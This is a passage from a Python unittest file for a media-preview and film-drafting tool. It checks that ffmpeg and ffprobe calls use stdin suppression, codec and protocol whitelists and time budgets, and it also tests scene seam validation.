        self.real = (subprocess.run, shutil.which, self.pm.CLIPS_BUDGET_S)
        self.pm.shutil.which = lambda name: "/usr/bin/" + name

    def tearDown(self):
        self.pm.subprocess.run, self.pm.shutil.which, self.pm.CLIPS_BUDGET_S = self.real
        super().tearDown()

    def fake(self, hang=()):
        def run(cmd, **kw):
            self.calls.append((cmd, kw))
            if any(h in cmd[-1] or h in cmd for h in hang):
                raise subprocess.TimeoutExpired(cmd, kw.get("timeout"))
            if cmd[0] == "ffprobe":
                return subprocess.CompletedProcess(cmd, 0, "duration=2.0\nwidth=160\nheight=90\n", "")
            with open(cmd[-1], "wb") as fh:
                fh.write(b"\xff\xd8\xff frame")
            return subprocess.CompletedProcess(cmd, 0, b"", b"")
        self.pm.subprocess.run = run

    def staged(self):
        with open(self.index, encoding="utf-8") as fh:
            return json.load(fh)["staged"]

    def run_pass(self):
        import contextlib
        with contextlib.redirect_stdout(io.StringIO()):
            self.pm.clip_frames(self.index, self.out, os.path.join(self.out, "sources", "previews"))

    def test_clip_calls_take_no_stdin_and_only_listed_codecs_within_the_call_timeout(self):
        self.fake()
        self.run_pass()
        self.assertEqual([len(c["frames"]) for c in self.staged()], [3, 3, 3])
        self.assertEqual(len(self.calls), 12)
        for cmd, kw in self.calls:
            i = cmd.index("-codec_whitelist")
            self.assertEqual(cmd[i + 1], self.pm.CLIP_CODECS)
            self.assertLess(i, cmd.index(cmd[-1] if cmd[0] == "ffprobe" else "-i"))
            self.assertIn("-protocol_whitelist", cmd)
            self.assertTrue(0 < kw["timeout"] <= self.pm.TIMEOUT)
            if cmd[0] == "ffmpeg":
                self.assertEqual(cmd[1], "-nostdin")

    def test_other_callers_get_no_stdin_and_no_codec_list(self):
        self.fake()
        facts, frames = self.pm.video(self.clips[0], self.tmp)
        self.assertEqual((facts, len(frames.split(", "))), ("2.0s, 160x90", 3))
        for cmd, kw in self.calls:
            self.assertNotIn("-codec_whitelist", cmd)
            self.assertEqual(kw["timeout"], self.pm.TIMEOUT)
        self.assertEqual([cmd[1] for cmd, _ in self.calls if cmd[0] == "ffmpeg"], ["-nostdin"] * 3)

    def test_a_clip_whose_calls_time_out_is_listed_with_no_frames_and_the_rest_go_on(self):
        self.fake(hang=(self.clips[1],))
        self.run_pass()
        self.assertEqual([len(c["frames"]) for c in self.staged()], [3, 0, 3])

    def test_one_timed_out_frame_is_left_out(self):
        self.fake(hang=("c1.mp4.50pct.jpg",))
        self.run_pass()
        self.assertEqual([len(c["frames"]) for c in self.staged()], [2, 3, 3])
        facts, frames = self.pm.video(self.clips[0], self.tmp)
        self.assertEqual(len(frames.split(", ")), 2, "a timed-out frame does not raise for any caller")

    def clock(self, step):
        now = [0.0]
        self.addCleanup(setattr, self.pm.time, "monotonic", self.pm.time.monotonic)
        self.pm.time.monotonic = lambda: now[0]
        self.fake()
        made = self.pm.subprocess.run

        def run(cmd, **kw):
            now[0] += step
            return made(cmd, **kw)
        self.pm.subprocess.run = run

    def test_no_call_starts_or_runs_past_the_budget_for_the_pass(self):
        self.clock(40)
        self.run_pass()
        self.assertEqual([kw["timeout"] for _, kw in self.calls], [90, 50, 10], "each call gets what is left of the pass")
        self.assertEqual([len(c["frames"]) for c in self.staged()], [2, 0, 0])
        self.assertLessEqual(self.pm.CLIPS_BUDGET_S, 100)

    def test_the_index_is_written_after_every_clip_so_a_pass_cut_off_keeps_its_frames(self):
        self.fake()
        made = self.pm.subprocess.run

        def run(cmd, **kw):
            if self.clips[1] in cmd:
                raise KeyboardInterrupt
            return made(cmd, **kw)
        self.pm.subprocess.run = run
        with self.assertRaises(KeyboardInterrupt):
            self.run_pass()
        self.assertEqual([len(c["frames"]) for c in self.staged()], [3, 0, 0])
        self.assertNotIn("/stale.jpg", json.dumps(self.staged()))

    def test_the_image_preview_call_takes_no_stdin(self):
        def run(cmd, **kw):
            self.calls.append((cmd, kw))
            if cmd[0] == "sips":
                return subprocess.CompletedProcess(cmd, 0, "pixelWidth: 4\npixelHeight: 4\nhasAlpha: yes\n", "")
            with open(cmd[-1], "wb") as fh:
                fh.write(b"png")
            return subprocess.CompletedProcess(cmd, 0, b"", b"")
        self.pm.subprocess.run = run
        facts, prev = self.pm.image(self.write("logo.png", b"png"), self.tmp)
        self.assertEqual((facts, bool(prev)), ("4x4, transparent", True))
        self.assertEqual([cmd[:2] for cmd, _ in self.calls if cmd[0] == "ffmpeg"], [["ffmpeg", "-nostdin"]])

    def test_once_the_pass_has_spent_its_budget_the_remaining_clips_have_no_frames(self):
        self.fake()
        self.pm.CLIPS_BUDGET_S = 0
        self.run_pass()
        self.assertEqual([c["frames"] for c in self.staged()], [[], [], []])
        self.assertEqual(self.calls, [])


class TestSeamRecordAndDraftScenes(Tmp):
    def test_every_inner_cut_needs_a_seam_entry(self):
        cuts = [0, 2, 4, 6]
        self.assertTrue(scene_tweak.validate_seams({"seams": []}, cuts))
        self.assertTrue(scene_tweak.validate_seams({"seams": [{"cut": 1, "t": 2, "elements": []}]}, cuts))
        self.assertEqual(scene_tweak.validate_seams({"seams": [{"cut": 1, "t": 2, "elements": []}, {"cut": 2, "t": 4, "elements": []}]}, cuts), [])

    def test_drafts_refuses_an_out_of_range_scene(self):
        self.write("film/timing.json", json.dumps({"cuts": [0, 2, 4]}))
        r = subprocess.run([sys.executable, os.path.join(SKILL, "scripts", "film", "drafts.py"), "--film", os.path.join(self.tmp, "film"),
                            "--scenes", "5"], capture_output=True, text=True, env={**os.environ, "HYPERFRAMES_BIN": "false"})
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("scenes 1 to 2", r.stderr)


if __name__ == "__main__":
    unittest.main()
